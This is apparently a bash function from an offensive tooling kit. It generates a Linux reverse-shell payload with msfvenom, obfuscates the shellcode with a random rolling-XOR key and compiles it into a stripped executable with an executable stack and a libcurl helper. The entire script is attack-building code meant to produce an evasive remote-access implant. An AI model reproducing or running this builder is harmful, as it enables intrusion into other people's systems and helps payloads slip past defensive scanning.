#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

get_linux_shellcode_reverse_shell() {
    prepare_generic_linux_shell
    payload_output="shellcode.c"
    payload_platform="linux"
    generate_msfvenom_payload
    HEX_SEED="0x$(od -An -N1 -tx1 /dev/urandom | tr -d ' ')"
    cp $SCRIPTDIR/../python/encode_payload.py .
    encoded_payload_output="$PWD/encoded_$payload_output"
    python encode_payload.py $payload_output $encoded_payload_output $HEX_SEED
    echo "Creating Linux executable..."
    if [[ -z $exploit_dir ]]; then
        exploit_dir="exploit_executable"
    fi
    linux_c_file_name="run_linux_shellcode.c"
    exploit_output="run_linux_shellcode"
    compile_command="gcc -o $exploit_output -z execstack -no-pie -s -O2 $linux_c_file_name curl_util.c -lcurl"
    compile_additional_files="curl_util.c curl_util.h"
    compile_preprocessor=-DENCODING_ROLLING_XOR
    compile_exploit=true
    exploit_type="payload"
    if [[ $target_os == "centos:8" ]] && [[ -z $extra_packages ]]; then
        extra_packages="libcurl-devel"
    fi
    if [[ -z $extra_packages ]]; then
        extra_packages="libcurl4-openssl-dev"
    fi
    create_linux_exploits_generic

}